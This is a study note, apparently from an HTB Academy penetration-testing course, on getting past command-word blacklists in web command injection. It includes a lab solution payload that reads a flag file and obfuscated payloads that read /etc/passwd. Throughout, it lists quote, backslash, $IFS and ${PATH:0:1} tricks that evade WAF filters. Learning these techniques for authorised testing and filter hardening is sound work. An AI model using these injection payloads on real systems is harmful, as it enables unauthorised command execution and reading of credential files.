---
tags:
  - cpts
  - web-exploitation
  - command-injection
  - obfuscation
  - waf-bypass
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🎭 Bypassing Blacklisted Commands

> [!ABSTRACT] Overview
> **Command Obfuscation** involves techniques to disguise commands and bypass word-based filters (blacklists). While single-character filters block specific operators, command blacklists block entire words (e.g., `whoami`, `cat`, `/etc/passwd`). By obfuscating the command string, we can alter its appearance to the filter while the underlying shell (Bash or CMD/PowerShell) interprets and executes it correctly.

---

## 🛡️ Understanding Command Blacklists

> [!INFO] Basic Command Blacklist Filter
> A basic command blacklist filter in PHP might look like this:
> ```php
> $blacklist = ['whoami', 'cat', 'ls', 'id', 'pwd', '/etc/passwd'];
> foreach ($blacklist as $word) {
>     if (strpos($_POST['ip'], $word) !== false) {
>         die("Invalid input");
>     }
> }
> ```
> **Key Characteristics:**
> - Checks for **exact string matches** of blacklisted words.
> - Often **case-sensitive** (depending on the implementation).
> - Can be bypassed through **shell-level obfuscation techniques**.
> - May block both commands (`cat`) and sensitive file paths (`/etc/passwd`).

> [!EXAMPLE] Testing for Command Blacklists
> After successfully bypassing character/operator filters, test if the commands themselves are blacklisted:
> ```http
> # Test basic command injection
> ip=127.0.0.1%0awhoami
> 
> # If blocked, the server responds with:
> Response: "Invalid input"
> ```
> *If the operator (`%0a`) worked previously but this payload fails, a **command-based filter** is active.*

---

## 🌐 Cross-Platform Obfuscation Techniques

> [!ATTENTION] Quote Injection (Linux & Windows)
> **Universal Method:** Works on both Bash (Linux) and CMD/PowerShell (Windows). The shell ignores empty quotes or quotes wrapping individual characters when parsing the command.
> 
> **Single Quotes (Linux/Bash):**
> ```bash
> w'h'o'am'i
> w'ho'ami
> wh'o'ami
> ```
> 
> **Double Quotes (Linux/Windows):**
> ```bash
> w"h"o"am"i
> w"ho"ami
> wh"o"ami
> ```
> 
> **Important Rules:**
> - ✅ Must use an **even number** of quotes (so they open and close properly).
> - ✅ **Cannot mix** quote types in the same string (e.g., `w'h"oami` will fail).
> - ✅ Works with **any command** (`cat`, `ls`, `id`, `whoami`).

> [!EXAMPLE] HTB Academy Lab Execution
> ```http
> POST /check HTTP/1.1
> Content-Type: application/x-www-form-urlencoded
> 
> ip=127.0.0.1%0aw'h'o'am'i
> ```
> **Result:** The filter sees `w'h'o'am'i` (not blacklisted), but Bash executes `whoami` and returns `root`.

---

## 🐧 Linux-Only Obfuscation Techniques

> [!EXAMPLE] Backslash Escaping
> In Bash, a backslash `\` escapes the next character. If the character doesn't need escaping, the backslash is simply ignored.
> ```bash
> w\ho\am\i
> wh\oami
> who\ami
> ```
> **Advantages:**
> - ✅ Works with an **odd or even** number of characters.
> - ✅ **Flexible placement** anywhere in the command.

> [!EXAMPLE] Positional Parameter (`$@`)
> In Bash, `$@` represents all positional parameters. When no parameters are passed, it evaluates to nothing (empty string) and is ignored during execution.
> ```bash
> who$@ami
> w$@hoami
> wh$@oami
> ```

> [!INFO] Combined Linux Techniques
> You can chain multiple obfuscation methods together to bypass highly restrictive WAFs:
> ```bash
> # Combining backslashes, quotes, and positional parameters
> w\h'o'$@ami
> 
> # Obfuscating the command and the file path simultaneously
> c'a'\t$@${PATH:0:1}etc${PATH:0:1}passwd
> ```

---

## 🪟 Windows-Only Obfuscation Techniques

> [!EXAMPLE] Caret Character (`^`) - CMD
> In Windows Command Prompt (CMD), the caret `^` is the escape character. Similar to the Linux backslash, it is ignored if placed before standard characters.
> ```batch
> who^ami
> w^ho^ami
> wh^o^ami
> ```

> [!EXAMPLE] Backtick Character (`` ` ``) - PowerShell
> In PowerShell, the backtick is the escape character.
> ```powershell
> who`ami
> wh`o`ami
> ```

---

## 🎯 HTB Academy Lab Solution

> [!SUCCESS] Challenge: Command Blacklist Bypass
> **Target:** Find the content of `flag.txt` in the home folder of the previously discovered user (`1nj3c70r`).
> **Context:** We need to execute `cat /home/1nj3c70r/flag.txt`, but `cat`, `/`, and spaces are likely filtered.
> 
> **Step-by-Step Payload Construction:**
> ```http
> ip=127.0.0.1%0ac'a't$IFS${PATH:0:1}home${PATH:0:1}1nj3c70r${PATH:0:1}flag.txt
> ```
> 
> **Payload Breakdown:**
> | Component | Purpose |
> |---|---|
> | `127.0.0.1` | Valid IP to pass initial application validation. |
> | `%0a` | Newline injection operator (bypasses `;` or `&` filters). |
> | `c'a't` | "cat" command obfuscated with single quotes. |
> | `$IFS` | Space character replacement (Internal Field Separator). |
> | `${PATH:0:1}` | Extracts the first character of the `$PATH` variable, which is `/`. |
> | `home` | Directory name. |
> | `1nj3c70r` | Username discovered in the previous step. |
> | `flag.txt` | Target filename. |
> 
> **Actual executed command:** `cat /home/1nj3c70r/flag.txt`
> **✅ Answer:** `HTB{...}` *(Extract the exact flag string from the response)*.

---

## 🧪 Advanced Obfuscation & Testing Methodology

> [!CHECK] File Reading & Directory Listing Examples
> **Obfuscating `cat /etc/passwd`:**
> ```bash
> # Method 1: Quotes + Environment Variables
> c'a't$IFS${PATH:0:1}e't'c${PATH:0:1}p'a'sswd
> 
> # Method 2: Backslash Escaping  
> c\a\t$IFS${PATH:0:1}e\tc${PATH:0:1}pa\sswd
> ```
> 
> **Obfuscating `ls -la /home`:**
> ```bash
> # Method 1: Quote Obfuscation + $IFS
> l's'$IFS-l'a'$IFS${PATH:0:1}h'o'me
> 
> # Method 2: Tab Replacement (%09) + Quotes
> l's'%09-l'a'%09${PATH:0:1}h'o'me
> ```

> [!INFO] Systematic Testing Methodology
> When facing an unknown WAF or filter, test systematically:
> 1. **Identify Blacklisted Commands:** Test `whoami`, `id`, `cat`, `ls`, `pwd` individually.
> 2. **Test Obfuscation Methods:** Try single quotes (`w'h'oami`), double quotes (`w"h"oami`), and backslashes (`w\hoami`).
> 3. **Test Space Bypasses:** Try `$IFS`, `${IFS}`, `%09` (Tab), `%20` (URL encoded space), and `{cmd,cmd}`.
> 4. **Test Path Bypasses:** Use `${PATH:0:1}` for `/`, or environment variables like `$HOME` or `$PWD`.

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> **✅ Universal Techniques:**
> - **Quote injection** (`w'h'oami`) works across almost all platforms and shells.
> - **Environment variables** (`$IFS` for spaces, `${PATH:0:1}` for `/`) provide immense flexibility when specific characters are blacklisted.
> 
> **🎯 Platform-Specific Techniques:**
> - **Linux:** Backslash (`\`) escaping and positional parameters (`$@`).
> - **Windows:** Caret (`^`) for CMD and Backtick (`` ` ``) for PowerShell.
> 
> **🔧 Best Practices for Penetration Testers:**
> - **Test systematically:** Change one variable at a time to understand exactly what the WAF is blocking.
> - **Combine methods:** Complex filters often require chaining newline bypasses, space replacements, and command obfuscation simultaneously.
> - **Use automation:** Tools like Burp Suite Intruder or custom Python scripts can rapidly iterate through obfuscation permutations to find the exact bypass string.